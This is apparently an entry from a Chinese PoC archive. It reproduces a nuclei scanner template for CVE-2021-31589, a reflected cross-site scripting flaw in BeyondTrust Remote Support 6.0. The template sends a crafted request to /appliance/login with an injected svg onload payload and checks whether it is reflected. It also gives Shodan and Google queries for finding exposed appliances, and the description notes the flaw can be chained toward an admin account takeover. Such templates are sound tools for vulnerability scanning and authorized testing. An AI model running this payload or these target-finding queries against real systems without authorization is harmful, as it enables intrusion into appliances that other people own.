---
title: 'beyond-trust-xss: BeyondTrust Remote Support 6.0 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: beyondtrust
product: BeyondTrust Remote Support 6.0
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/beyond-trust-xss.yaml
biupoc_url: https://poc.biu.life/ti/_l5-NhnFUPNqWaVRSfuDJUsOPl-qP5udBslQwCYDtYRnN0fzMs5Jiuw4mW8hLmtoA5Z667Wpe6oMzyGD3sX7QQFoS2DmEb99z4052ohuj54moeTa7scU
references:
- https://www.exploit-db.com/exploits/50632
- https://nvd.nist.gov/vuln/detail/CVE-2021-31589
- https://github.com/advisories/GHSA-fw8v-3m7h-4jwg
- http://packetstormsecurity.com/files/165408/BeyondTrust-Remote-Support-6.0-Cross-Site-Scripting.html
- https://www.sentinelone.com/vulnerability-database/cve-2021-31589/
- https://cloud.tencent.com/developer/article/1928866
- https://www.cybersecurity-help.cz/vdb/SB2022031415
- https://www.acunetix.com/vulnerabilities/web/beyondtrust-secure-remote-access-base-xss-cve-2021-31589/
---

# beyond-trust-xss: BeyondTrust Remote Support 6.0 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_l5-NhnFUPNqWaVRSfuDJUsOPl-qP5udBslQwCYDtYRnN0fzMs5Jiuw4mW8hLmtoA5Z667Wpe6oMzyGD3sX7QQFoS2DmEb99z4052ohuj54moeTa7scU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：BeyondTrust Remote Support 6.0
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Unauthenticated cross-site scripting (XSS) vulnerability in BeyondTrust Secure Remote Access Base Software through 6.0.1 allow remote attackers to inject arbitrary web script or HTML. Remote attackers could acheive full admin access to the appliance, by tricking the administrator into creating a new admin account through an XSS/CSRF attack involving a crafted request to the /appliance/users?action=edit endpoint.

## PoC

```yaml
id: beyond-trust-xss

info:
  name: BeyondTrust Remote Support 6.0 - Cross-Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    Unauthenticated cross-site scripting (XSS) vulnerability in BeyondTrust Secure Remote Access Base Software through 6.0.1 allow remote attackers to inject arbitrary web script or HTML. Remote attackers could acheive full admin access to the appliance, by tricking the administrator into creating a new admin account through an XSS/CSRF attack involving a crafted request to the /appliance/users?action=edit endpoint.
  reference:
    - https://www.exploit-db.com/exploits/50632
  classification:
    cpe: cpe:2.3:a:beyondtrust:remote_support:*:*:*:*:*:*:*:*
    cwe-id: CWE-79,CWE-83
  metadata:
    verified: true
    max-request: 1
    vendor: beyondtrust
    product: remote_support
    shodan-query: html:"BeyondTrust"
    google-query: intext:"BeyondTrust" "Redistribution Prohibited"
  tags: beyondtrust,xss,intrusive,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/appliance/login?login[password]={{randstr}}%22%3E%3Csvg/onload=alert(document.domain)%3E&login[use_curr]=1&login[submit]=Change%20Password"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains(body, "<svg/onload=alert(document.domain)>") && contains(body, "beyondtrust")'
        condition: and
# digest: 4a0a00473045022100a926aebe5d1316addeb0e99f668961bc6435294a8afcde08f55f527cc956522702207ee053b94efb9139a82c1b93f23e707c35e269bc018f5880e869bb26b3557de0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_beyond-trust-xss-beyondtrust-remote-support-6-0-cross-site-scripting.yaml`](../../pocs/2025/2025_beyond-trust-xss-beyondtrust-remote-support-6-0-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/beyond-trust-xss.yaml
- https://www.exploit-db.com/exploits/50632
- https://nvd.nist.gov/vuln/detail/CVE-2021-31589
- https://github.com/advisories/GHSA-fw8v-3m7h-4jwg
- http://packetstormsecurity.com/files/165408/BeyondTrust-Remote-Support-6.0-Cross-Site-Scripting.html
- https://www.sentinelone.com/vulnerability-database/cve-2021-31589/
- https://cloud.tencent.com/developer/article/1928866
- https://www.cybersecurity-help.cz/vdb/SB2022031415
- https://www.acunetix.com/vulnerabilities/web/beyondtrust-secure-remote-access-base-xss-cve-2021-31589/
